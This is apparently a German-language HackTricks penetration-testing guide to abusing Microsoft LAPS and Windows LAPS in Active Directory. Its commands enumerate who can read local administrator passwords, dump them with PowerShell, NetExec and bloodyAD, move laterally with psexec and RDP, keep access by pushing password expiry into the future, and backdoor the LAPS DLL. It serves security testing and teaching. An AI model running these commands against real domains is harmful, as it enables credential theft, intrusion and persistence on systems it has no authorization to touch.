# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Derzeit gibt es **2 LAPS-Varianten** , denen du bei einer Sicherheitsanalyse begegnen kannst:

- **Legacy Microsoft LAPS**: Speichert das lokale Administratorkennwort in **`ms-Mcs-AdmPwd`** und den Ablaufzeitpunkt in **`ms-Mcs-AdmPwdExpirationTime`**.
- **Windows LAPS** (seit den Updates vom April 2023 in Windows integriert): Kann weiterhin den Legacy-Modus emulieren, verwendet im nativen Modus jedoch **`msLAPS-*`** -Attribute und unterstützt **Kennwortverschlüsselung**, **Kennwortverlauf**, sowie **die Sicherung des DSRM-Kennworts** für Domänencontroller.

LAPS dient dazu, **lokale Administratorkennwörter** zu verwalten und sie auf domänengebundenen Computern **eindeutig, zufällig und regelmäßig zu ändern** . Wenn du diese Attribute lesen kannst, kannst du dich in der Regel als **lokaler Administrator** auf dem betroffenen Host anmelden. In vielen Umgebungen ist nicht nur das Lesen des Kennworts selbst interessant, sondern auch die Frage, **wem Zugriff auf die Kennwortattribute delegiert wurde** .

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>Attribute von Legacy Microsoft LAPS

Bei Computerobjekten in der Domäne fügt die Implementierung von Legacy Microsoft LAPS zwei Attribute hinzu:<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**: **Administratorkennwort im Klartext**
- **`ms-Mcs-AdmPwdExpirationTime`**: **Ablaufzeitpunkt des Kennworts**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows-LAPS-Attribute

Windows LAPS im nativen Modus fügt Computerobjekten mehrere neue Attribute hinzu:<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**: Kennwortdaten im Klartext, als JSON gespeichert, wenn die Verschlüsselung nicht aktiviert ist
- **`msLAPS-PasswordExpirationTime`**: geplanter Ablaufzeitpunkt
- **`msLAPS-EncryptedPassword`**: aktuelles verschlüsseltes Kennwort
- **`msLAPS-EncryptedPasswordHistory`**: Verlauf verschlüsselter Kennwörter
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**: verschlüsselte DSRM-Kennwortdaten für Domänencontroller
- **`msLAPS-CurrentPasswordVersion`**: GUID-basierte Versionsverfolgung, die von neueren Erkennungsmechanismen für Rollbacks verwendet wird (Forest-Schema von Windows Server 2025)

Wenn **`msLAPS-Password`** lesbar ist, enthält der Wert ein JSON-Objekt mit dem Kontonamen, dem Aktualisierungszeitpunkt und dem Kennwort im Klartext, zum Beispiel:<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>Prüfen, ob aktiviert

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>Zugriff auf LAPS-Kennwörter

Sie können die **rohe LAPS-Richtlinie herunterladen** von `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol` und anschließend **`Parse-PolFile`** aus dem [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser)-Paket verwenden, um diese Datei in ein menschenlesbares Format umzuwandeln.

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>PowerShell-Cmdlets für das ältere Microsoft LAPS

Wenn das ältere LAPS-Modul installiert ist, sind in der Regel die folgenden Cmdlets verfügbar:

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>PowerShell-Cmdlets für Windows LAPS

Das native Windows LAPS wird mit einem neuen PowerShell-Modul und neuen Cmdlets ausgeliefert:

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

Hier sind einige operative Details wichtig:<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** verarbeitet automatisch **älteres LAPS**, **Windows LAPS im Klartext** und **verschlüsseltes Windows LAPS**.
- Wenn das Passwort verschlüsselt ist und Sie es zwar **lesen** , aber nicht **entschlüsseln** können, gibt das Cmdlet Metadaten wie **`Source`**, **`DecryptionStatus`** und **`AuthorizedDecryptor`** zurück, selbst wenn es das Passwort nicht im Klartext zurückgeben kann.
- Bei **verschlüsseltem Windows LAPS** sind **Leseberechtigung** und **Entschlüsselungsberechtigung** **getrennte Kontrollen**. Lesezugriff auf die OU bzw. das Objekt bedeutet nicht automatisch, dass Sie **`msLAPS-EncryptedPassword`** entschlüsseln können.
- Der **Passwortverlauf** ist nur verfügbar, wenn die **Windows-LAPS-Verschlüsselung** aktiviert ist.
- Auf Domänencontrollern kann die zurückgegebene Quelle **`EncryptedDSRMPassword`** sein.

Dies ist bei einer Sicherheitsbewertung nützlich, da das Feld **`AuthorizedDecryptor`** angibt, **für welchen Benutzer oder welche Gruppe der Blob verschlüsselt wurde**. So kann aus einem fehlgeschlagenen Passwortabruf ein neues Ziel für eine Rechteausweitung werden.

### PowerView / LDAP

Mit **PowerView** lässt sich auch herausfinden, **wer das Passwort lesen und auslesen kann**:

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

Wenn **`msLAPS-Password`** lesbar ist, analysieren Sie das zurückgegebene JSON und entnehmen Sie **`p`** das Passwort und **`n`** den Namen des verwalteten lokalen Administratorkontos.

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

Das Feld **`n`** ist bei neueren Bereitstellungen wichtig, da die **automatische Kontoverwaltung von Windows LAPS** ein **benutzerdefiniertes Konto** anstelle des integrierten Kontos **`Administrator`** verwenden kann, und neuere Systeme mit **Windows 11 24H2 / Windows Server 2025** können den Kontonamen sogar **zufällig ändern** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / Remote-Tools

Moderne Tools unterstützen sowohl das ältere Microsoft LAPS als auch Windows LAPS.

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- Aktuelle Versionen von **NetExec** unterstützen **`ms-Mcs-AdmPwd`**, **`msLAPS-Password`** und **`msLAPS-EncryptedPassword`**.
- **`pyLAPS`** ist weiterhin nützlich, um von Linux aus **das ältere Microsoft LAPS** zu verwenden, unterstützt aber nur **`ms-Mcs-AdmPwd`**.
- Neuere plattformübergreifende Tools wie **`LAPS4LINUX`**, auf **`dpapi-ng`** basierende Tools und aktuelle **NetExec** -Workflows können **native Windows-LAPS** auch von Nicht-Windows-Hosts aus verwalten.
- Wenn in der Umgebung **verschlüsseltes Windows LAPS** verwendet wird, reicht ein einfacher LDAP-Lesezugriff nicht aus; Sie müssen außerdem ein **autorisierter Entschlüsseler** sein (oder über gleichwertiges Entschlüsselungsmaterial verfügen, etwa offline verfügbares DPAPI-NG-Stammschlüsselmaterial der Domäne).<sup>[[5]](#references)</sup>
- Unter **Windows 11 24H2 / Windows Server 2025** sollten Sie nicht davon ausgehen, dass das verwaltete lokale Administratorkonto immer **`Administrator`** heißt. Die automatische Kontoverwaltung kann ein benutzerdefiniertes Konto erstellen und optional dessen Namen zufällig festlegen. Ermitteln Sie daher zuerst den Kontonamen über **`n`** / **`Account`** , bevor Sie **`--laps`** in großem Umfang verwenden.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>Missbrauch der Verzeichnissynchronisierung

Wenn Sie über Berechtigungen zur **Verzeichnissynchronisierung** auf Domänenebene verfügen, statt über direkten Lesezugriff auf jedes Computerobjekt, kann LAPS dennoch interessant sein.

Die Kombination aus **`DS-Replication-Get-Changes`** und **`DS-Replication-Get-Changes-In-Filtered-Set`** oder **`DS-Replication-Get-Changes-All`** kann verwendet werden, um **vertrauliche / durch RODC gefilterte** Attribute wie das ältere **`ms-Mcs-AdmPwd`** zu synchronisieren. BloodHound bildet dies als **`SyncLAPSPassword`** ab. Unter [DCSync](dcsync.md) finden Sie Hintergrundinformationen zu Replikationsrechten.

## LAPSToolkit

Das [LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) erleichtert die Aufzählung von LAPS mit mehreren Funktionen.<sup>[[6]](#references)</sup>\
Eine davon ist das Analysieren von **`ExtendedRights`** für **alle Computer mit aktiviertem LAPS** . Dadurch werden insbesondere **Gruppen** angezeigt, an die das Recht zum **Lesen von LAPS-Kennwörtern delegiert wurde**. Dabei handelt es sich oft um Benutzer in geschützten Gruppen.\
Ein **Konto** , das einen **Computer zu einer Domäne hinzugefügt** hat, erhält `All Extended Rights` für diesen Host. Dieses Recht ermöglicht dem **Konto** , **Kennwörter zu lesen**. Bei der Aufzählung wird möglicherweise ein Benutzerkonto angezeigt, das das LAPS-Kennwort eines Hosts lesen kann. Das kann uns dabei helfen, gezielt **bestimmte AD-Benutzer** anzusprechen, die LAPS-Kennwörter lesen können.

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>LAPS-Kennwörter mit NetExec / CrackMapExec auslesen

Wenn Sie keine interaktive PowerShell-Sitzung haben, können Sie diese Berechtigung über LDAP aus der Ferne missbrauchen:

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

Damit werden alle LAPS-Geheimnisse ausgelesen, auf die der Benutzer zugreifen kann. So können Sie sich mit einem anderen lokalen Administratorkennwort lateral im Netzwerk bewegen.

## <span class="translation-source-anchor" id="using-laps-password"></span>LAPS-Kennwort verwenden

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS-Persistenz

### <span class="translation-source-anchor" id="expiration-date"></span>Ablaufdatum

Sobald Sie Administratorrechte haben, können Sie **die Kennwörter abrufen** und **verhindern** , dass ein Computer sein **Kennwort** **aktualisiert** , indem Sie **das Ablaufdatum in die Zukunft setzen**.

Älteres Microsoft LAPS:

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

Das native Windows LAPS verwendet stattdessen **`msLAPS-PasswordExpirationTime`** :

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> Das Kennwort wird weiterhin rotiert, wenn ein **Administrator** **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`** verwendet, oder wenn **Die Kennwortablaufzeit darf nicht länger als gemäß Richtlinie erforderlich sein** aktiviert ist.

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>Vorbehalt zum Zurücksetzen von Snapshots bei neueren Windows-LAPS-Versionen

Ältere Tricks zum Zurücksetzen von Snapshots / Images sind bei aktuellen **Windows-LAPS** -Installationen **weniger zuverlässig** . Unter **Windows 11 24H2 / Windows Server 2025**, wenn das Gesamtstrukturschema **`msLAPS-CurrentPasswordVersion`** (**Gesamtstrukturschema von Windows Server 2025**) enthält, vergleicht der Client eine lokal zwischengespeicherte GUID mit dem in AD gespeicherten Wert und **rotiert das Kennwort sofort** , wenn durch ein Rollback ein **inkonsistenter Zustand** entsteht.

In der Praxis bedeutet das, dass Persistenz auf Basis von Snapshots oder Versuche, ein älteres bekanntes lokales Administratorkennwort wiederherzustellen, schnell zunichtegemacht werden können, anstatt bis zum nächsten regulären Ablauf zu bestehen.<sup>[[2]](#references)</sup>

Dieser Schutz gilt nur für **AD-gestütztes Windows LAPS** und hängt weiterhin davon ab, dass der zurückgesetzte Computer sich wieder bei AD **authentifizieren** kann. Kann der Computer nicht mehr mit AD kommunizieren, können **Kennworthistorie** oder **Zugriff auf AD-Sicherungen** noch helfen.

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>Vorbehalt zur Manipulation der automatischen Kontoverwaltung

Wenn die **automatische Kontoverwaltung** aktiviert ist, verwaltet Windows LAPS den Lebenszyklus des verwalteten lokalen Administratorkontos. Unerwartete Versuche, dieses Konto umzubenennen, neu zu konfigurieren oder anderweitig zu manipulieren, können mit **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`** abgewiesen werden, sodass Persistenz, die auf der unbemerkten Änderung des verwalteten LAPS-Kontos beruht, auf neueren Endgeräten weniger zuverlässig ist.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>Historische Kennwörter aus AD-Sicherungen wiederherstellen

Wenn **Windows-LAPS-Verschlüsselung + Kennworthistorie** aktiviert ist, können eingebundene AD-Sicherungen zu einer zusätzlichen Quelle für Geheimnisse werden. Wenn du auf einen eingebundenen AD-Snapshot zugreifen und den **Wiederherstellungsmodus** verwenden kannst, lassen sich ältere gespeicherte Kennwörter abfragen, ohne mit einem aktiven DC zu kommunizieren.<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

Dies ist vor allem bei **Diebstahl von AD-Sicherungen**, **Missbrauch der Offline-Forensik** oder **Zugriff auf Notfallwiederherstellungsmedien** relevant.

### <span class="translation-source-anchor" id="backdoor"></span>Hintertür

Der ursprüngliche Quellcode für das veraltete Microsoft LAPS ist [hier](https://github.com/GreyCorbel/admpwd) zu finden. Daher ist es möglich, eine Hintertür in den Code einzubauen (zum Beispiel in die Methode `Get-AdmPwdPassword` in `Main/AdmPwd.PS/Main.cs`), die auf irgendeine Weise **neue Kennwörter exfiltriert oder an anderer Stelle speichert**.

Anschließend kompilierst du die neue `AdmPwd.PS.dll` und lädst sie auf den Computer unter `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll` hoch (und änderst den Änderungszeitpunkt).

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Einführung in Microsoft LAPS – Lösung für lokale Administratorkennwörter](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Windows-LAPS-Schema und Rechteerweiterungen für Active Directory in Windows Server](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Erste Schritte mit Windows LAPS und Active Directory in Windows Server](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Kontoverwaltungsmodi von Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [Interna von LAPS 2.0 – XPN Infosec Blog](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit – leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
